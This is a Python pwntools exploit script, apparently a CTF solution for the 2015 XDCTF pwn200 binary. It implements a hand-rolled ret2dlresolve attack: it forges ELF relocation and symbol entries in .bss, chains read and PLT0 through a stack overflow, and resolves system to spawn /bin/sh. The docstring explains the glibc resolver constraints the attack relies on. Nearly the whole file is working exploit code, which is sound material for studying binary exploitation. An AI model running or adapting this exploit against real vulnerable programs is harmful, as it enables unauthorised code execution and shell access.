#!/usr/bin/env python3
"""ret2dlresolve, hand-rolled: build Elf32_Rel / Elf32_Sym ourselves.

Same target as ``ret2dlresolve.py`` (2015-XDCTF-pwn200) but without
``pwnlib.rop.Ret2dlresolvePayload``.  Every number below is derived from the
dynamic section, and the two "magic" requirements of glibc's ``_dl_fixup`` are
handled explicitly:

1. i386's PLT0 pushes a **byte offset** into ``DT_JMPREL`` (not an index), so
   ``reloc_index = r_offset_of_fake_rel - DT_JMPREL``;
2. ``_dl_fixup`` also reads ``DT_VERSYM[sym_index]``.  The fake symbol must be
   placed at an address whose versym entry is a valid (here: zero) value,
   otherwise ld.so dereferences a random ``l_versions[]`` slot.  Index 0x227
   satisfies both ``sym_addr = DT_SYMTAB + 0x227*16`` (writable .bss) and
   ``DT_VERSYM + 0x227*2`` pointing at a 0x0000 word inside .text.

Layout (all inside one writable page):

    0x0804a400  Elf32_Rel   r_offset = 0x0804a500 (fake GOT)
                            r_info   = (0x227 << 8) | 7
    0x0804a43c  Elf32_Sym   st_name  = "system" - DT_STRTAB
                            st_info  = 0x12 (GLOBAL | FUNC)
    0x0804a460  "system\\0"
    0x0804a468  "/bin/sh\\0"
"""
from __future__ import annotations

import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from pwn import ELF, context, flat, log, p32  # noqa: E402

from common import pwnkit, targets  # noqa: E402

NAME = "ret2dlresolve"
T = targets.CHALLENGES[NAME]
BIN = targets.binary(NAME)
OFFSET = T["offset"]

BASE = 0x0804A400
FAKE_REL_OFF = 0x00
FAKE_SYM_OFF = 0x3C
STR_OFF = 0x60
BINSH_OFF = STR_OFF + len(b"system\x00")
FAKE_GOT = BASE + 0x100
SYM_INDEX = 0x227          # see module docstring
JMP_SLOT = 7


def build_payload(elf: ELF | None = None) -> bytes:
    if elf is None:
        elf = ELF(str(BIN), checksec=False)
    jmprel = elf.dynamic_value_by_tag("DT_JMPREL")
    symtab = elf.dynamic_value_by_tag("DT_SYMTAB")
    strtab = elf.dynamic_value_by_tag("DT_STRTAB")
    plt0 = elf.get_section_by_name(".plt").header.sh_addr

    rel_addr = BASE + FAKE_REL_OFF
    sym_addr = BASE + FAKE_SYM_OFF
    str_addr = BASE + STR_OFF
    binsh = BASE + BINSH_OFF

    assert sym_addr == symtab + SYM_INDEX * 16, "fake sym must land exactly on the table slot"
    assert rel_addr >= BASE, "rel must be writable"
    reloc_offset = rel_addr - jmprel          # i386: byte offset, not index

    rel = p32(FAKE_GOT) + p32((SYM_INDEX << 8) | JMP_SLOT)
    sym = (p32(str_addr - strtab) + p32(0) + p32(0)
           + bytes([0x12, 0, 0, 0]))

    stage = bytearray(0x100)
    stage[FAKE_REL_OFF:FAKE_REL_OFF + len(rel)] = rel
    stage[FAKE_SYM_OFF:FAKE_SYM_OFF + len(sym)] = sym
    stage[STR_OFF:STR_OFF + len(b"system\x00")] = b"system\x00"
    stage[BINSH_OFF:BINSH_OFF + 8] = b"/bin/sh\x00"

    # read(0, BASE, <whatever>) then PLT0 with the forged relocation
    pop2 = 0x0804864A       # pop edi; pop ebp; ret  (__libc_csu_init)
    chain = flat(
        p32(elf.plt["read"]), p32(pop2), p32(0), p32(BASE),
        p32(plt0), p32(reloc_offset), p32(0), p32(binsh),
    )
    log.info(f"rel@{rel_addr:#x} sym@{sym_addr:#x} str@{str_addr:#x} "
             f"reloc_offset={reloc_offset:#x} sym_index={SYM_INDEX:#x}")
    return flat({OFFSET: chain, 0x100: bytes(stage)})


def exploit(io, elf: ELF) -> None:
    io.sendline(build_payload(elf))
    io.interactive()


def main() -> int:
    args = pwnkit.parse_args()
    elf = pwnkit.prepare(BIN, args)
    if args.payload_out:
        pwnkit.dump_payload(args.payload_out, build_payload(elf))
        return 0
    exploit(pwnkit.start(BIN, args), elf)
    return 0


if __name__ == "__main__":
    sys.exit(main())
